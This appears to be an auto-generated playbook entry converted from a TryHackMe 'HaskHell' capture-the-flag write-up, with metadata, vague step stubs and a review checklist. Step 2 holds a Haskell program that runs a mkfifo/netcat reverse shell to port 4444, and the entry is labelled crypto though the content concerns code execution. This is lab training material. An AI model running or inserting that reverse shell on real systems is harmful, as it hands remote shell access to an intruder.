---
id: challenge-haskhell-1992a7
name: HaskHell
description: Public tryhackme write-up for HaskHell.
category: crypto
triggers: [haskhell, general, tryhackme]
tools: [dirb, netcat, python, file]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: chrispritchard-ctf-writeups-94b802afcef4
source_type: challenge
version: 1.0.0
level: technique
depends_on: [crypto-category-overview]
references: [skill:crypto-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# HaskHell

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `chrispritchard-ctf-writeups-94b802afcef4.json` (`TECH-087CA957DFD677C8`)
**Source validation:** `imported`

## When to use

- HaskHell
- general
- TryHackMe

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output. Documented artifact: import System.Cmd main = system "ls"

### 2. Documented command 2

Run the documented command 2 and inspect its output. Documented artifact: import System.Cmd main = system "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {target_ip} 4444 >/tmp/f"

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
